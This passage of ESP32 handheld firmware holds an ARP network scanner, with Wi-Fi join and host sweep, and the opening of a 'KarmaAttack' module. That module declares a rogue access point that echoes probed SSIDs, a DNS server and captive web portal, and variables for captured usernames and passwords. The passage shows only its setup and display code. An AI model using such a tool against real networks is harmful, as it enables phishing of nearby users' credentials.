    return;
  }
  size_t n = strlen(src);
  if (n > maxChars) {
    n = maxChars;
  }
  if (n >= dstSz) {
    n = dstSz - 1;
  }
  memcpy(dst, src, n);
  dst[n] = '\0';
}

static struct netif* staNetif() {
  if (netif_default && netif_is_up(netif_default) &&
      !ip4_addr_isany_val(*netif_ip4_addr(netif_default))) {
    return netif_default;
  }
  for (struct netif* n = netif_list; n != nullptr; n = n->next) {
    if (netif_is_up(n) && !ip4_addr_isany_val(*netif_ip4_addr(n))) {
      return n;
    }
  }
  return netif_default;
}

static void displayBusy(const char* line1, const char* line2) {
  tft.drawFastHLine(0, 19, 240, UI_LINE);
  wifiClearBody(TFT_BLACK);
  s_lastRenderedIndex = -1;
  s_lastRenderedPage = -1;
  tft.setTextSize(1);
  tft.setTextColor(GREEN, FEATURE_BG);
  tft.setCursor(10, 50);
  tft.println(line1);
  if (line2 && line2[0]) {
    tft.setTextColor(GREEN, FEATURE_BG);
    tft.setCursor(10, 65);
    tft.println(line2);
  }
}

static void displayBusyWithLoading(const char* line1, const char* line2) {
  displayBusy(line1, line2);
  loading(40, GREEN /* Mark 1.28: was 110x10=1.1s blocking before scan */, 0, 0, 1, true) /* Mark 1.23 animated skull, no 3s freeze */;
  // Restore the status lines after the centered loading bitmap.
  tft.setTextSize(1);
  tft.setTextColor(GREEN, FEATURE_BG);
  tft.setCursor(10, 50);
  tft.println(line1);
  if (line2 && line2[0]) {
    tft.setCursor(10, 65);
    tft.println(line2);
  }
}

static constexpr int COL_LEFT_X = 10;
static constexpr int COL_RIGHT_MARGIN = 4;

static void drawApRow(int i, int y, bool isSel) {
  char name[16];
  if (s_aps[i].ssid[0]) {
    truncCopy(name, sizeof(name), s_aps[i].ssid, 11);
    if (strlen(s_aps[i].ssid) > 11) {
      strcat(name, "...");
    }
  } else {
    snprintf(name, sizeof(name), "(hidden)");
  }

  char left[28];
  snprintf(left, sizeof(left), "%02d: %s", i + 1, name);

  char right[28];
  snprintf(right, sizeof(right), "%d  Ch%u  %s",
           (int)s_aps[i].rssi, (unsigned)s_aps[i].channel,
           authShort(s_aps[i].authmode));

  tft.fillRect(0, y, SCREEN_WIDTH, LIST_ROW_H, TFT_BLACK);
  tft.setCursor(2, y);
  tft.setTextColor(isSel ? ORANGE : FEATURE_BG, FEATURE_BG);
  tft.print(isSel ? ">" : " ");

  const bool openNet = (s_aps[i].authmode == WIFI_AUTH_OPEN);
  const uint16_t fg = isSel ? ORANGE : (openNet ? ORANGE : WHITE);
  const int rightW = tft.textWidth(right);
  const int rightX = SCREEN_WIDTH - COL_RIGHT_MARGIN - rightW;

  tft.setTextColor(fg, FEATURE_BG);
  tft.setCursor(COL_LEFT_X, y);
  tft.print(left);

  tft.setCursor(rightX, y);
  tft.print(right);
}

static void drawHostRow(int i, int y, bool isSel) {
  char left[28];
  IPAddress ip(s_hosts[i].ip);
  snprintf(left, sizeof(left), "%02d: %d.%d.%d.%d",
           i + 1, ip[0], ip[1], ip[2], ip[3]);

  char mac[18];
  snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
           s_hosts[i].mac[0], s_hosts[i].mac[1], s_hosts[i].mac[2],
           s_hosts[i].mac[3], s_hosts[i].mac[4], s_hosts[i].mac[5]);

  tft.fillRect(0, y, SCREEN_WIDTH, LIST_ROW_H, TFT_BLACK);
  tft.setCursor(2, y);
  tft.setTextColor(isSel ? ORANGE : FEATURE_BG, FEATURE_BG);
  tft.print(isSel ? ">" : " ");

  const int macW = tft.textWidth(mac);
  const int macX = SCREEN_WIDTH - COL_RIGHT_MARGIN - macW;

  tft.setTextColor(isSel ? ORANGE : WHITE, FEATURE_BG);
  tft.setCursor(COL_LEFT_X, y);
  tft.print(left);

  tft.setTextColor(isSel ? ORANGE : UI_DIM_TEXT, FEATURE_BG);
  tft.setCursor(macX, y);
  tft.print(mac);
}

static void drawListCommon(bool fullRedraw, int count, const char* header,
                           void (*drawRow)(int, int, bool)) {
  tft.drawFastHLine(0, 19, 240, UI_LINE);
  tft.setTextSize(1);

  if (s_scanning) {
    return;
  }

  if (count == 0) {
    wifiClearBody(TFT_BLACK);
    s_lastRenderedIndex = -1;
    s_lastRenderedPage = -1;
    tft.setTextColor(GREEN);
    tft.setCursor(10, 50);
    if (s_phase == Phase::ApList) {
      tft.println("No networks found.");
    } else {
      tft.println("No hosts found.");
    }
    tft.setCursor(10, 65);
    tft.println("Press Rescan.");
    drawTabBar("Rescan", false, "Prev", true, "Next", true);
    return;
  }

  const int perPage = networksPerPage();
  if (s_currentIndex < 0) {
    s_currentIndex = 0;
  }
  if (s_currentIndex >= count) {
    s_currentIndex = max(0, count - 1);
  }
  s_currentPage = s_currentIndex / max(1, perPage);

  const bool pageChanged = (s_currentPage != s_lastRenderedPage);
  const bool needFull = fullRedraw || pageChanged || (s_lastRenderedIndex < 0);

  if (!needFull && s_lastRenderedIndex != s_currentIndex) {
    const int prev = s_lastRenderedIndex;
    const int now = s_currentIndex;
    const int start = s_currentPage * perPage;
    if (prev >= start && prev < start + perPage) {
      drawRow(prev, LIST_FIRST_ROW_Y + (prev - start) * LIST_ROW_H, false);
    }
    if (now >= start && now < start + perPage) {
      drawRow(now, LIST_FIRST_ROW_Y + (now - start) * LIST_ROW_H, true);
    }
    s_lastRenderedIndex = s_currentIndex;
    return;
  }

  if (!needFull) {
    return;
  }

  wifiClearBody(TFT_BLACK);

  tft.setTextColor(GREEN);
  tft.setCursor(10, LIST_HEADER_Y);
  tft.println(header);

  char page_buf[20];
  snprintf(page_buf, sizeof(page_buf), "Page %d/%d",
           s_currentPage + 1, max(1, (count + perPage - 1) / perPage));
  tft.setCursor(180, LIST_HEADER_Y);
  tft.setTextColor(GREEN);
  tft.println(page_buf);

  int y = LIST_FIRST_ROW_Y;
  const int start_index = s_currentPage * perPage;
  const int end_index = min(start_index + perPage, count);
  for (int i = start_index; i < end_index && y < wifiListBottomY(); i++) {
    drawRow(i, y, i == s_currentIndex);
    y += LIST_ROW_H;
  }

  drawTabBar("Rescan", false, "Prev", s_currentIndex <= 0, "Next",
             s_currentIndex >= count - 1);
  s_lastRenderedIndex = s_currentIndex;
  s_lastRenderedPage = s_currentPage;
}

static void drawScreen(bool fullRedraw) {
  if (s_phase == Phase::ApList) {
    drawListCommon(fullRedraw, s_apCount, "Join Network:", drawApRow);
  } else {
    drawListCommon(fullRedraw, s_hostCount, "ARP Hosts:", drawHostRow);
  }
  updateNavLabels();
}

/* Mark 1.33 async entry scan (audit 16/31): begin returns at once,
 * arpScannerLoop polls, Exit stays alive (was sync scanNetworks).
 * The ARP sweep itself stays batched but now polls Exit per batch. */
static void finishArpScan(int n) {
  if (n > 0) {
    for (int i = 0; i < n && s_apCount < MAX_APS; i++) {
      ApEntry& e = s_aps[s_apCount];
      truncCopy(e.ssid, sizeof(e.ssid), WiFi.SSID(i).c_str(), 32);
      const uint8_t* bssid = WiFi.BSSID(i);
      if (bssid) {
        memcpy(e.bssid, bssid, 6);
      } else {
        memset(e.bssid, 0, 6);
      }
      e.rssi = (int8_t)WiFi.RSSI(i);
      e.channel = (uint8_t)WiFi.channel(i);
      e.authmode = WiFi.encryptionType(i);
      s_apCount++;
    }
  }
  if (s_apCount > 1) {
    qsort(s_aps, s_apCount, sizeof(ApEntry), compareApRssi);
  }
  WiFi.scanDelete();
  s_scanning = false;
  s_lastRenderedPage = -1;
  soundPlay(s_apCount > 0 ? SoundFx::ScanDone : SoundFx::Error);
  drawScreen(true);
}

static void scanAccessPoints() {
  if (s_scanning) {
    return;
  }
  s_scanning = true;
  s_phase = Phase::ApList;
  s_apCount = 0;
  s_currentIndex = 0;
  s_currentPage = 0;
  s_lastRenderedPage = -1;
  displayBusyWithLoading("Scanning.", "Looking for networks.");
  updateNavLabels();
  disconnectSta();
  if (!wifiAsyncScanBegin("ArpScanner")) { // checked STA mode inside (audit 12)
    s_scanning = false;
    drawScreen(true);
    wifiShowRadioError("ARP Scanner", "STA scan failed");
  }
}

static void pollArpScan() {
  if (!s_scanning || s_phase != Phase::ApList) {
    return; // Hosts phase = ARP sweep, not the async AP scan
  }
  const int n = wifiAsyncScanPoll("ArpScanner");
  if (n == -2) {
    return;
  }
  finishArpScan(n);
}

static bool promptPassword(const char* ssid,String& outPass) {
  OnScreenKeyboardConfig cfg;
  static char t1[48]; snprintf(t1,sizeof(t1),"Wi-Fi: %.32s",ssid?ssid:"");
  cfg.titleLine1 = t1;
  cfg.titleLine2 = "Enter password. SHOW/HIDE top-right";
  cfg.maskInput = true;
  osKeyboardUseStandardLayout(cfg);
  cfg.maxLen = 63;
  cfg.shuffleNames = nullptr;
  cfg.shuffleCount = 0;
  cfg.buttonsY = 195;
  cfg.backLabel = "Back";
  cfg.middleLabel = nullptr;
  cfg.okLabel = "Join";
  cfg.enableShuffle = false;
  cfg.requireNonEmpty = true;
  cfg.emptyErrorMsg = "Password required!";

  OnScreenKeyboardResult r = showOnScreenKeyboard(cfg, "");
  resetTouchNavHeldState();
  s_uiDrawn = false;

  float v = readBatteryVoltage();
  drawStatusBar(v, true);
  redrawTouchButtonBar();

  if (!r.accepted || r.text.length() == 0) {
    return false;
  }
  outPass = r.text;
  return true;
}

static bool connectToAp(const ApEntry& ap, const char* password) {
  displayBusyWithLoading("Connecting.", ap.ssid[0] ? ap.ssid : "(hidden)");

  if (!wifiModeChecked(WIFI_STA, "ArpScanner")) { // Mark 1.33 audit 12
    wifiShowRadioError("ARP Scanner", "STA mode failed");
    return false;
  }
  WiFi.disconnect(true, true);
  delay(40);

  if (ap.authmode == WIFI_AUTH_OPEN || !password || !password[0]) {
    WiFi.begin(ap.ssid, nullptr, ap.channel, ap.bssid, true);
  } else {
    WiFi.begin(ap.ssid, password, ap.channel, ap.bssid, true);
  }

  const uint32_t start = millis();
  while (WiFi.status() != WL_CONNECTED) {
    if (feature_exit_requested || isButtonPressed(BTN_SELECT) || featureExitButtonPressed()) {
      WiFi.disconnect(true, true);
      return false;
    }
    if (millis() - start > CONNECT_TIMEOUT_MS) {
      WiFi.disconnect(true, true);
      return false;
    }
    delay(50);
    updateStatusBar();
  }
  truncCopy(s_joinedSsid, sizeof(s_joinedSsid), ap.ssid, 32);
  settingsSaveWifi(ap.ssid,password?password:"");
  return true;
}

static void disconnectSta() {
  if (WiFi.getMode() != WIFI_OFF) {
    WiFi.disconnect(true, true);
  }
  s_joinedSsid[0] = '\0';
}

static bool hostAlreadyStored(uint32_t ip) {
  for (int i = 0; i < s_hostCount; i++) {
    if (s_hosts[i].ip == ip) {
      return true;
    }
  }
  return false;
}

static void tryStoreHost(uint32_t ipU32, const uint8_t mac[6]) {
  if (s_hostCount >= MAX_HOSTS || hostAlreadyStored(ipU32)) {
    return;
  }
  HostEntry& h = s_hosts[s_hostCount];
  h.ip = ipU32;
  memcpy(h.mac, mac, 6);
  s_hostCount++;
}

static void runArpSweep() {
  s_scanning = true;
  s_phase = Phase::Hosts;
  s_hostCount = 0;
  s_currentIndex = 0;
  s_currentPage = 0;
  s_lastRenderedPage = -1;

  if (WiFi.status() != WL_CONNECTED) {
    s_scanning = false;
    displayBusy("Not connected.", "Join a network first.");
    delay(700);
    s_phase = Phase::ApList;
    drawScreen(true);
    return;
  }

  displayBusy("ARP Scanning.", "Probing local subnet.");
  updateNavLabels();

  // Stable progress line under the status text (no wipe / no status-bar churn).
  int lastProgHosts = -1;
  auto paintHostProgress = [&]() {
    if (s_hostCount == lastProgHosts) {
      return;
    }
    lastProgHosts = s_hostCount;
    char prog[32];
    snprintf(prog, sizeof(prog), "Found %-3d hosts   ", s_hostCount);
    tft.setTextSize(1);
    tft.setTextColor(UI_DIM_TEXT, FEATURE_BG);
    tft.setCursor(10, 80);
    tft.print(prog);
  };
  paintHostProgress();

  struct netif* nif = staNetif();
  if (!nif) {
    s_scanning = false;
    displayBusy("ARP failed.", "No network interface.");
    delay(700);
    drawScreen(true);
    return;
  }

  const uint32_t localIp = (uint32_t)WiFi.localIP();
  const uint32_t mask = (uint32_t)WiFi.subnetMask();
  const uint32_t network = localIp & mask;
  const uint32_t broadcast = network | (~mask);

  uint32_t startHost = network + 1;
  uint32_t endHost = (broadcast > startHost) ? (broadcast - 1) : startHost;
  if (endHost < startHost) {
    endHost = startHost;
  }

  // Cap sweep size for UI responsiveness on large subnets.
  uint32_t total = endHost - startHost + 1;
  if (total > (uint32_t)ARP_MAX_HOSTS_SWEEP) {
    const uint32_t base = localIp & 0xFFFFFF00u;
    startHost = base + 1;
    endHost = base + 254;
    if (startHost < network + 1) startHost = network + 1;
    if (endHost > broadcast - 1) endHost = broadcast - 1;
  }

  // Always include gateway if present.
  const uint32_t gw = (uint32_t)WiFi.gatewayIP();
  if (gw != 0 && gw != localIp) {
    ip4_addr_t target;
    target.addr = gw;
    etharp_request(nif, &target);
    delay(ARP_BATCH_WAIT_MS);
    struct eth_addr* eth = nullptr;
    const ip4_addr_t* tip = nullptr;
    if (etharp_find_addr(nif, &target, &eth, &tip) >= 0 && eth) {
      tryStoreHost(gw, eth->addr);
      paintHostProgress();
    }
  }

  uint32_t batchIps[ARP_BATCH];
  int batchCount = 0;
  uint8_t statusTick = 0;

  for (uint32_t host = startHost; host <= endHost; host++) {
    // Mark 1.33: Exit alive during sweep (was only a flag nobody set)
    if (feature_exit_requested || featureExitButtonPressed() ||
        isButtonPressed(BTN_SELECT)) {
      soundPlay(SoundFx::Back);
      feature_exit_requested = true;
      break;
    }
    if (host == localIp || host == broadcast || host == network) {
      continue;
    }
    batchIps[batchCount++] = host;
    if (batchCount >= ARP_BATCH) {
      for (int i = 0; i < batchCount; i++) {
        ip4_addr_t target;
        target.addr = batchIps[i];
        etharp_request(nif, &target);
      }
      delay(ARP_BATCH_WAIT_MS);
      for (int i = 0; i < batchCount; i++) {
        ip4_addr_t target;
        target.addr = batchIps[i];
        struct eth_addr* eth = nullptr;
        const ip4_addr_t* tip = nullptr;
        if (etharp_find_addr(nif, &target, &eth, &tip) >= 0 && eth) {
          tryStoreHost(batchIps[i], eth->addr);
        }
      }
      batchCount = 0;
      paintHostProgress();
      if ((++statusTick & 0x07) == 0) {
        updateStatusBar();
      }
    }
  }

  if (batchCount > 0) {
    for (int i = 0; i < batchCount; i++) {
      ip4_addr_t target;
      target.addr = batchIps[i];
      etharp_request(nif, &target);
    }
    delay(ARP_BATCH_WAIT_MS);
    for (int i = 0; i < batchCount; i++) {
      ip4_addr_t target;
      target.addr = batchIps[i];
      struct eth_addr* eth = nullptr;
      const ip4_addr_t* tip = nullptr;
      if (etharp_find_addr(nif, &target, &eth, &tip) >= 0 && eth) {
        tryStoreHost(batchIps[i], eth->addr);
      }
    }
    paintHostProgress();
  }

  // Also record ourselves.
  {
    uint8_t mac[6];
    WiFi.macAddress(mac);
    tryStoreHost(localIp, mac);
  }

  if (s_hostCount > 1) {
    qsort(s_hosts, s_hostCount, sizeof(HostEntry), compareHostIp);
  }

  s_scanning = false;
  s_lastRenderedPage = -1;
  drawScreen(true);
}

static void joinSelectedAp() {
  if (s_phase != Phase::ApList || s_apCount <= 0) {
    return;
  }
  if (s_currentIndex < 0 || s_currentIndex >= s_apCount) {
    return;
  }

  const ApEntry& ap = s_aps[s_currentIndex];
  String password;

  if (ap.authmode != WIFI_AUTH_OPEN) {
    if (!promptPassword(ap.ssid,password)) {
      drawScreen(true);
      return;
    }
  }

  if (!connectToAp(ap, password.c_str())) {
    displayBusy("Join failed.", "Check password / signal.");
    delay(900);
    s_phase = Phase::ApList;
    drawScreen(true);
    return;
  }

  runArpSweep();
}

static void handleNavButtons() {
  const unsigned long now = millis();
  if (now - s_lastBtnMs < BTN_DEBOUNCE_MS) {
    (void)isButtonPressedEdge(BTN_LEFT);
    (void)isButtonPressedEdge(BTN_RIGHT);
    (void)isButtonPressedEdge(BTN_UP);
    (void)isButtonPressedEdge(BTN_DOWN);
    return;
  }

  if (s_scanning) {
    return;
  }

  const int count = (s_phase == Phase::ApList) ? s_apCount : s_hostCount;

  if (isButtonPressedEdge(BTN_LEFT)) {
    soundPlay(SoundFx::Select);
    if (s_phase == Phase::ApList) {
      scanAccessPoints();
    } else {
      runArpSweep();
    }
    s_lastBtnMs = now;
    return;
  }

  if (isButtonPressedEdge(BTN_RIGHT)) {
    soundPlay(s_phase == Phase::ApList ? SoundFx::Select : SoundFx::Back);
    if (s_phase == Phase::ApList) {
      joinSelectedAp();
    } else {
      disconnectSta();
      s_phase = Phase::ApList;
      s_hostCount = 0;
      s_currentIndex = 0;
      s_currentPage = 0;
      s_lastRenderedPage = -1;
      drawScreen(true);
    }
    s_lastBtnMs = now;
    return;
  }

  if (isButtonPressedEdge(BTN_DOWN)) {
    if (count > 0) {
      s_currentIndex = (s_currentIndex + 1) % count;
      drawScreen(false);
    }
    s_lastBtnMs = now;
    return;
  }
  if (isButtonPressedEdge(BTN_UP)) {
    if (count > 0) {
      s_currentIndex = (s_currentIndex - 1 + count) % count;
      drawScreen(false);
    }
    s_lastBtnMs = now;
    return;
  }
}

static void handleTouch() {
  int x, y;
  if (!feature_active || !readTouchXY(x, y)) {
    return;
  }
  if (s_scanning) {
    return;
  }

  const int count = (s_phase == Phase::ApList) ? s_apCount : s_hostCount;
  const int perPage = networksPerPage();
  if (y >= LIST_FIRST_ROW_Y && y < wifiListBottomY() && count > 0) {
    const int row = (y - LIST_FIRST_ROW_Y) / LIST_ROW_H;
    const int idx = s_currentPage * perPage + row;
    if (row >= 0 && row < perPage && idx < count) {
      soundPlay(SoundFx::Select);
      s_currentIndex = idx;
      drawScreen(false);
      delay(120);
      if (s_phase == Phase::ApList) {
        joinSelectedAp();
      }
    }
  }
}

static void runUI() {
  static int iconX[ICON_NUM] = {220, 10};
  static int iconY = STATUS_BAR_Y_OFFSET;
  static const unsigned char* icons[ICON_NUM] = {
      bitmap_icon_undo,
      bitmap_icon_go_back};

  if (!s_uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      }
    }
    tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
    s_uiDrawn = true;
  }

  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;

  switch (animationState) {
    case 0:
      break;
    case 1:
      if (millis() - lastAnimationTime >= 150) {
        tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
        animationState = 2;
        lastAnimationTime = millis();
      }
      break;
    case 2:
      if (millis() - lastAnimationTime >= 200) {
        animationState = 3;
        lastAnimationTime = millis();
      }
      break;
    case 3:
      if (activeIcon == 0) {
        if (s_phase == Phase::ApList) {
          scanAccessPoints();
        } else {
          runArpSweep();
        }
      }
      animationState = 0;
      activeIcon = -1;
      break;
  }

  static unsigned long lastTouchCheck = 0;
  if (millis() - lastTouchCheck >= 50) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) {
      if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
            if (icons[i] != NULL && animationState == 0) {
              if (i == 1) {
                feature_exit_requested = true;
              } else {
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                animationState = 1;
                activeIcon = i;
                lastAnimationTime = millis();
              }
            }
            break;
          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

static void teardown() {
  wifiAsyncScanAbort(); // Mark 1.33 exit during entry scan
  disconnectSta();
  WiFi.scanDelete();
  s_scanning = false;
}

void exit() { // Mark 1.31
  teardown();
  wifiRadioResetForMenu();
  wifiFeatureLog("ArpScanner", "exit");
}

void arpScannerSetup() {
  if (!wifiHeapGuardOk("ArpScanner")) { feature_exit_requested = true; return; }
  pauseBackgroundRadioTasks();
  setTouchButtonInputEnabled(true);
  featureClearContent(FEATURE_BG);

  setupTouchscreen();
  s_uiDrawn = false;
  s_phase = Phase::ApList;
  s_apCount = 0;
  s_hostCount = 0;
  s_currentIndex = 0;
  s_currentPage = 0;
  s_scanning = false;
  s_lastRenderedIndex = -1;
  s_lastRenderedPage = -1;
  s_joinedSsid[0] = '\0';

  float v = readBatteryVoltage();
  drawStatusBar(v, true);
  redrawTouchButtonBar();
  runUI();
  updateNavLabels();

  tft.drawFastHLine(0, 19, 240, UI_LINE);
  scanAccessPoints();
}

void arpScannerLoop() {
  if (feature_exit_requested) {
    teardown();
    return;
  }
  if (feature_active && (isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
    teardown();
    feature_exit_requested = true;
    return;
  }

  pollArpScan(); // Mark 1.33 async entry scan
  handleNavButtons();
  handleTouch();
  updateStatusBar();
  runUI();
  maintainTouchNavBar();

  if (feature_exit_requested) {
    teardown();
  }
  delay(5); // Mark 1.33 idle yield (audit 32)
}

}  // namespace ArpScanner


namespace KarmaAttack {

#define SCREEN_WIDTH 240
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 2
#define LINE_HEIGHT 12

static constexpr int TERM_CAPACITY = 24;
static constexpr int CARDS_Y = 42;
static constexpr int CARD_H = 34;
static constexpr int CARD_W = 70;
static constexpr int CARD_GAP = 7;
static constexpr int CARD_MARGIN = 8;
static constexpr int INFO_ROW_H = 16;
static constexpr int AP_Y = 82;
static constexpr int TOP_Y = 98;
static constexpr int BAR_ZONE_W = 30;
static constexpr int ACT_LABEL_Y = 118;
static constexpr int TERM_TOP_Y = 134;
static constexpr int MAX_PROBE_SSIDS = 32;
static constexpr unsigned long HOP_MS = 800;
static constexpr unsigned long AP_SWITCH_MS = 2500;
static constexpr unsigned long BEACON_GAP_MS = 15;
static constexpr unsigned long BTN_DEBOUNCE_MS = 200;
static constexpr unsigned long STATS_MS = 1000;
static constexpr uint16_t DNS_PORT = 53;
static constexpr const char* kTestSsids[] = {"TestKarma", "FreeWiFi", "HomeWiFi", "Mortal-DIV"};
static constexpr int kTestSsidCount = 4;

struct ProbeSsid {
  char ssid[33];
  uint16_t hits;
  int8_t rssi;
  uint8_t channel;
  uint32_t lastSeenMs;
};

static ProbeSsid s_list[MAX_PROBE_SSIDS];
static int s_count = 0;

static bool s_running = false;
static bool s_uiDrawn = false;
static bool s_headerDirty = true;
static bool s_portalUp = false;
static bool s_karmaSuppressDraw = false; // Mark 1.31
static unsigned long s_lastBtnMs = 0;
static unsigned long s_lastHopMs = 0;
static unsigned long s_lastApSwitchMs = 0;
static unsigned long s_lastBeaconMs = 0;
static unsigned long s_lastStatsMs = 0;
static uint8_t s_channel = 6;
static uint8_t s_beaconIdx = 0;
static int s_activeApIndex = -1;
static uint32_t s_probeFrames = 0;
static uint32_t s_namedProbes = 0;
static uint32_t s_beaconsSent = 0;
static uint32_t s_beaconRate = 0;
static uint32_t s_beaconsAtMark = 0;
static unsigned long s_rateMarkMs = 0;
static uint8_t s_lastClients = 0;

static char s_apSsid[33] = "";
static char s_lastUser[32] = "";
static char s_lastPass[32] = "";
static uint16_t s_credCount = 0;

static String s_term[TERM_CAPACITY];
static uint16_t s_termColor[TERM_CAPACITY];
static int s_termLines = 0;

static DNSServer s_dns;
static WebServer s_server(80);
static portMUX_TYPE s_mux = portMUX_INITIALIZER_UNLOCKED;
static volatile bool s_logPending = false;
static char s_pendingLog[48];
static uint16_t s_pendingLogColor = UI_TEXT;

static uint8_t s_beaconFrame[128];
static uint8_t s_srcMac[6] = {0x02, 0x00, 0x00, 0x00, 0x00, 0x01};

static char s_hdrCacheAp[52] = "";
static char s_hdrCacheTop[52] = "";
static char s_cardCache[3][10] = {"", "", ""};
static uint16_t s_cardColor[3] = {0, 0, 0};
static int s_barsCache = -2;
static bool s_navDrawnRunning = false;
static bool s_navDrawn = false;
static bool s_chromeDrawn = false;

static void runUI();
static void drawDashboard(bool full);
static void updateHeader(bool force = false);
static void updateNavLabels(bool force = false);
static void logLine(const String& text, uint16_t color);
static void flushPendingLog();
static void startKarma();
static void stopKarma();
static void clearLearned();
static void promptAddSsid();
static void ensurePortal();
static void stopPortal();
static void maybeSwitchAp();
static void sendNextBeacon();
static void hopIfNeeded();
static void paintTextLine(int y, int x, int w, char* cache, size_t cacheSz, const char* text, uint16_t color);
static void invalidateHeaderCache();
static void tickBeaconRate();
static void truncSsid(char* out, size_t n, const char* ssid, size_t maxChars);
static bool bestSsidSnapshot(ProbeSsid& out);
static int cardX(int i);
static void drawStatCardsChrome();
static void paintStatCardValue(int i, const char* value, uint16_t color);
static int rssiBars(int8_t rssi);
static void drawSignalBars(int x, int baseY, int bars);
static bool paintTextLineEx(int y, int x, int w, char* cache, size_t cacheSz, const char* text, uint16_t color);
static bool paintInfoRow(int y, char* cache, size_t cacheSz, const char* text, uint16_t color,
                         int textMaxW);

static int termVisibleLines() {
  return min(TERM_CAPACITY, wifiMaxLinesInZone(TERM_TOP_Y, LINE_HEIGHT));
}

static void invalidateHeaderCache() {
  s_hdrCacheAp[0] = '\0';
  s_hdrCacheTop[0] = '\0';
  s_cardCache[0][0] = '\0';
  s_cardCache[1][0] = '\0';
  s_cardCache[2][0] = '\0';
  s_cardColor[0] = 0;
  s_cardColor[1] = 0;
  s_cardColor[2] = 0;
  s_barsCache = -2;
}

static int cardX(int i) {
  return CARD_MARGIN + i * (CARD_W + CARD_GAP);
}

static void drawStatCardsChrome() {
  static const char* kLabels[3] = {"SSIDS", "TX/S", "CLIENTS"};
  tft.setTextDatum(MC_DATUM);
  tft.setTextFont(1);
  for (int i = 0; i < 3; i++) {
    const int x = cardX(i);
    tft.fillRoundRect(x, CARDS_Y, CARD_W, CARD_H, 4, UI_FG);
    tft.drawRoundRect(x, CARDS_Y, CARD_W, CARD_H, 4, UI_LINE);
    tft.setTextColor(UI_DIM_TEXT, UI_FG);
    tft.drawString(kLabels[i], x + CARD_W / 2, CARDS_Y + 8);
  }
  tft.setTextDatum(TL_DATUM);
}

static void paintStatCardValue(int i, const char* value, uint16_t color) {
  if (i < 0 || i > 2 || !value) {
    return;
  }
  if (strcmp(s_cardCache[i], value) == 0 && s_cardColor[i] == color) {
    return;
  }
  const int x = cardX(i);
  tft.fillRect(x + 2, CARDS_Y + 16, CARD_W - 4, CARD_H - 18, UI_FG);
  tft.setTextDatum(MC_DATUM);
  tft.setTextFont(2);
  tft.setTextColor(color, UI_FG);
  tft.drawString(value, x + CARD_W / 2, CARDS_Y + 24);
  tft.setTextDatum(TL_DATUM);
  tft.setTextFont(1);
  strncpy(s_cardCache[i], value, sizeof(s_cardCache[i]) - 1);
  s_cardCache[i][sizeof(s_cardCache[i]) - 1] = '\0';
  s_cardColor[i] = color;
}

static int rssiBars(int8_t rssi) {
  if (rssi >= -55) return 4;
  if (rssi >= -67) return 3;
  if (rssi >= -78) return 2;
  if (rssi >= -88) return 1;
  return 0;
}

static void drawSignalBars(int x, int baseY, int bars) {
  for (int i = 0; i < 4; i++) {
    const int h = 3 + i * 2;
    const int bx = x + i * 5;
    const int by = baseY - h;
    const uint16_t c = (i < bars) ? ORANGE : UI_LINE;
    tft.fillRect(bx, by, 3, h, c);
  }
}

static void truncSsid(char* out, size_t n, const char* ssid, size_t maxChars) {
  if (!out || n == 0) {
    return;
  }
  if (!ssid) {
    out[0] = '\0';
    return;
  }
  const size_t len = strlen(ssid);
  if (len <= maxChars || maxChars < 2 || n < 2) {
    strncpy(out, ssid, n - 1);
    out[n - 1] = '\0';
    return;
  }
  const size_t keep = maxChars - 1;
  if (keep >= n) {
    strncpy(out, ssid, n - 1);
    out[n - 1] = '\0';
    return;
  }
  memcpy(out, ssid, keep);
  out[keep] = '~';
  out[keep + 1] = '\0';
}

static void tickBeaconRate() {
  const unsigned long now = millis();
  if (s_rateMarkMs == 0) {
    s_rateMarkMs = now;
    s_beaconsAtMark = s_beaconsSent;
    s_beaconRate = 0;
    return;
  }
  if (now - s_rateMarkMs < 1000) {
    return;
  }
  s_beaconRate = s_beaconsSent - s_beaconsAtMark;
  s_beaconsAtMark = s_beaconsSent;
  s_rateMarkMs = now;
}

static bool bestSsidSnapshot(ProbeSsid& out) {
  bool ok = false;
  portENTER_CRITICAL(&s_mux);
  if (s_count > 0) {
    int best = 0;
    for (int i = 1; i < s_count; i++) {
      if (s_list[i].hits > s_list[best].hits) {
        best = i;
      } else if (s_list[i].hits == s_list[best].hits &&
                 s_list[i].lastSeenMs > s_list[best].lastSeenMs) {
        best = i;
      }
    }
    out = s_list[best];
    ok = true;
  }
  portEXIT_CRITICAL(&s_mux);
  return ok;
}

static bool paintTextLineEx(int y, int x, int w, char* cache, size_t cacheSz, const char* text, uint16_t color) {
  if (!text) {
    text = "";
  }
  if (cache && strcmp(cache, text) == 0) {
    return false;
  }

  tft.setTextFont(1);
  tft.setTextSize(1);
  const int oldW = (cache && cache[0]) ? tft.textWidth(cache) : 0;
  const int newW = text[0] ? tft.textWidth(text) : 0;
  int clearW = oldW > newW ? oldW : newW;
  clearW += 4;
  if (clearW > w) {
    clearW = w;
  }
  if (clearW < 1) {
    clearW = 1;
  }

  tft.fillRect(x, y, clearW, LINE_HEIGHT, TFT_BLACK);
  tft.setTextColor(color, FEATURE_BG);
  tft.setCursor(x, y);
  tft.print(text);
  if (cache && cacheSz > 0) {
    strncpy(cache, text, cacheSz - 1);
    cache[cacheSz - 1] = '\0';
  }
  return true;
}

